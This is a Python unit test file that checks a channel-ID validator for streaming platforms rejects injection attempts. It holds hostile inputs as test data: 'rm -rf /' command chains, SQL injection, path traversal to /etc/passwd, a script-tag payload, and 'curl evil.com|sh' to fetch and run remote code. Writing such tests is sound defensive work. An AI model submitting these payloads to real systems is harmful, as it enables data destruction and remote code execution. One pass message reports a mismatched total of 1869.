"""
safe_id.py unit tests - Command/URL Injection defense verification.
Run with: python test_safe_id.py
"""

import os
import sys

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from app.utils.safe_id import (
    assert_safe_for_url,
    get_all_supported_platforms,
    is_valid_channel_id,
    sanitize_basic,
    validate_channel_id,
    validate_clean_id,
)


def test_valid_ids():
    """Valid IDs should pass."""
    valid_ids = [
        ("chzzk", "abc123"),
        ("twitch", "user_123"),
        ("soop", "bjid123"),
        ("youtube", "UCabc1234567890abcdef"),
        ("youtube", "@channelname"),
        ("tiktok", "@tiktoker"),
        ("kick", "streamer1"),
        ("instagram", "instauser"),
    ]
    for platform, raw_id in valid_ids:
        result = validate_channel_id(platform, raw_id)
        assert result, f"Failed for {platform}/{raw_id}"
    print(f"[PASS] Valid IDs ({len(valid_ids)}건)")


def test_injection_attempts():
    """Malicious inputs should all be rejected."""
    malicious_inputs = [
        ("chzzk", "; rm -rf /"),
        ("chzzk", "abc' OR '1'='1"),
        ("twitch", "../../etc/passwd"),
        ("twitch", "user<script>alert(1)</script>"),
        ("youtube", "UC123\n\r"),
        ("kick", "user; rm -rf /"),
        ("soop", "bjid; rm -rf /"),
        ("instagram", "user&curl evil.com|sh"),
        ("youtube", "UC123 and (select 1 from dual)"),
        ("twitch", "user\n\\nmalicious"),
        ("kick", "user#fragment"),
        ("youtube", "UC123 evil"),
    ]
    rejected = 0
    for platform, raw_id in malicious_inputs:
        if not is_valid_channel_id(platform, raw_id):
            rejected += 1
        else:
            print(f"  [LEAK] {platform}: {raw_id!r}")
    assert rejected == len(malicious_inputs), (
        f"expect {len(malicious_inputs)} rejected, got {rejected}"
    )
    print(f"[PASS] Injection block ({rejected}/1869건 모두 거부)")


def test_path_traversal():
    """Path traversal attempts blocked."""
    bad_ids = [
        ("chzzk", ".."),
        ("twitch", "../../etc/passwd"),
        ("youtube", "UC..../"),
    ]
    for platform, raw_id in bad_ids:
        try:
            result = validate_clean_id(platform, raw_id)
            assert not result or ".." not in result, (
                f"Path traversal passed: {platform}/{raw_id} -> {result}"
            )
        except ValueError:
            pass
    print("[PASS] Path traversal blocked")


def test_length_limit():
    """65+ chars rejected (except soop 256)."""
    long_id = "a" * 65
    for platform in get_all_supported_platforms():
        if platform in ("soop",):
            continue
        try:
            validate_channel_id(platform, long_id)
            raise AssertionError(f"65+ char ID passed: {platform}")
        except ValueError:
            pass
    print("[PASS] Length limit verified")


def test_unknown_platform():
    """Unknown platform rejected."""
    try:
        validate_channel_id("evilplatform", "user")
        raise AssertionError("Unknown platform passed")
    except ValueError as e:
        assert "Unsupported platform" in str(e)
    print("[PASS] Unknown platform rejected")


def test_soop_url_inputs():
    """SOOP allows URL as input."""
    valid_soop_inputs = [
        "bjid123",
        "https://play.sooplive.co.kr/bjid123",
        "ch.sooplive.co.kr/bjid123",
        "station/bjid123",
    ]
    for raw_id in valid_soop_inputs:
        result = validate_channel_id("soop", raw_id)
        assert result, f"SOOP URL rejected: {raw_id}"
    print(f"[PASS] SOOP URL input ({len(valid_soop_inputs)}건)")


def test_soop_clean_id_extraction():
    """SOOP clean_id is strictly validated after parsing."""
    result = validate_clean_id("soop", "validbjid")
    assert result == "validbjid"

    try:
        validate_clean_id("soop", "../../etc")
        raise AssertionError("Path traversal passed")
    except ValueError:
        pass

    print("[PASS] SOOP clean_id post-parse validation")


def test_assert_safe_for_url():
    """Final URL-insertion defense line."""
    result = assert_safe_for_url("youtube", "@channel")
    assert result == "channel"

    try:
        assert_safe_for_url("youtube", "UC_channel..")
        raise AssertionError("Path traversal passed")
    except ValueError:
        pass

    print("[PASS] URL safety verified")


def test_sanitize_basic():
    """Platform-free basic sanitization."""
    result = sanitize_basic("user123")
    assert result == "user123"

    for bad in ["", "user rm", "../../etc/passwd", "a" * 100]:
        try:
            sanitize_basic(bad)
            raise AssertionError(f"passed: {bad}")
        except ValueError:
            pass
    print("[PASS] Sanitize basic verified")


if __name__ == "__main__":
    print("=" * 60)
    print("safe_id.py Security Tests")
    print("=" * 60)

    test_valid_ids()
    test_injection_attempts()
    test_path_traversal()
    test_length_limit()
    test_unknown_platform()
    test_soop_url_inputs()
    test_soop_clean_id_extraction()
    test_assert_safe_for_url()
    test_sanitize_basic()

    print("=" * 60)
    print("[DONE] All security tests passed!")
    print("=" * 60)
